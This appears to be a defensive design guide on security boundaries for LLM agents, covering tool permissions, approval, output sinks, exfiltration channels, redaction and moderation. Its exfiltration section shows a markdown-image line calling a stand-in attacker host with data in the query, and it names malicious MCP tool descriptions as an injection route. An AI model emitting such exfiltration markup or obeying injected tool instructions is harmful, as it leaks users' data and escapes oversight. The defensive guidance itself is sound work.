# Tool and output boundaries

## Tool permissions

For every tool, write down:

| Field | Example | Rule |
|---|---|---|
| Name | `ticket.create` | Verb plus resource; no ambiguous names. |
| Side effect | write | Read and write are different tools. |
| Scope | tenant, project | Narrower than the user's full authority. |
| Credential | short-lived, task-scoped | Never the user's session token. |
| Input schema | strict, typed | Validate before execution; reject unknown fields. |
| Rate / budget | per minute, per session | Contain abuse and loops. |
| Approval | required for high impact | Bound to the exact action. |
| Audit | principal, args, result | Redacted, retained per policy. |

Design rules:

- **Separate propose from execute.** The model proposes a structured action; code validates it, checks policy, obtains approval if needed, and executes.
- **Do not expose a generic shell or SQL tool.** If unavoidable, sandbox it, run read-only where possible, and restrict the target.
- **Scope credentials to the task and tenant.** A confused deputy acts with whatever authority the tool holds.
- **Deny by default.** An unknown tool or argument is rejected, not coerced.
- **Make tools idempotent or key them.** Retries and duplicate approvals must not repeat effects.
- **Treat tool descriptions and results as untrusted.** A malicious MCP server can put instructions in a description.

## Human approval

Approval is a control only when it is specific, informed, and enforced below the model.

- **Specific:** bind to a digest of tool name, arguments, target, and amount. Re-display them in the approval UI.
- **Informed:** show consequences, not a paraphrased summary from the same model that proposed the action.
- **Fresh:** expire quickly; reject if anything changed.
- **Enforced:** the execution path checks the approval record; the model cannot bypass it.
- **Audited:** who approved, when, what they saw, and what executed.
- **Not a rubber stamp:** batch approvals of unbounded actions defeat the control.

The OWASP Agentic Top 10 calls the failure to do this human-agent trust exploitation and excessive agency; the mechanism is the same.

## Output handling by sink

| Sink | Safe default | Never |
|---|---|---|
| HTML/DOM | Encode text; sanitize with a reviewed library; CSP | Insert raw model HTML; `innerHTML` with model text |
| Markdown | Render with a sanitizer; disallow raw HTML or script | Trust the renderer's defaults blindly |
| SQL | Parameterized queries; read-only role for generated queries | String interpolation |
| Shell | No shell; structured argv; sandbox | `exec` of model text |
| Code execution | Isolated sandbox, no network, no secrets | Run in the app process |
| File path | Resolve, canonicalize, confine to a root | Join model text to a path |
| URL / redirect | Allow-list scheme and host | Open redirect, `javascript:` |
| HTTP header | Validate charset and length | Model text in a header |
| Another model/agent | Re-label as untrusted | Let it carry authority forward |
| Email / message | Allow-list recipients; approval | Send to arbitrary addresses |

The principle: the sink validates for its own context. The model is not responsible for escaping.

## Data exfiltration

Egress channels are easy to miss:

- markdown images (`![](https://attacker/?data=...)`) rendered by a UI or email client;
- links the user is invited to click;
- tool calls to HTTP, email, webhook, or file-write tools;
- logs, traces, and error messages shipped to a third party;
- embeddings and cached responses in a shared store;
- another agent or sub-agent with broader access.

Controls:

- allow-list outbound domains and recipients;
- proxy and strip remote images;
- minimize the data placed in context in the first place;
- put canary strings in sensitive context and alert if they appear outbound;
- cap bytes per session and per tool;
- separate "read" and "send" capabilities, with approval for send.

## Redaction and PII

- Classify fields before they enter a prompt. Use the project's data classifications; do not invent a legal one.
- Redact secrets and unnecessary personal data at the boundary, not in the prompt.
- Tokenize identifiers when the task only needs stable references.
- Keep raw data out of logs and traces by default; if retained, restrict access and set a retention period.
- Test with a canary value and assert it never appears in the prohibited stores.
- Deletion must reach prompts stored for debugging, embeddings, and caches, not only the primary database.

## Moderation

Moderation is a product-policy filter on input or output. It can reduce harmful content, but:

- it is probabilistic and can be bypassed;
- it does not prevent injection, tool abuse, or data leakage;
- thresholds and categories are a policy decision owned by the product, not a security guarantee;
- record what was blocked and why, without storing the harmful payload longer than policy allows.

## Agent-specific boundaries

- Cap steps, tokens, time, and spend; detect repeated identical calls.
- Give each sub-agent the narrowest role, not a copy of the parent's authority.
- Authenticate agent-to-agent messages; do not trust a name in a payload.
- Validate memory writes; attribute them; expire them; allow rollback.
- Keep a kill switch and an audit trail that can attribute every action.
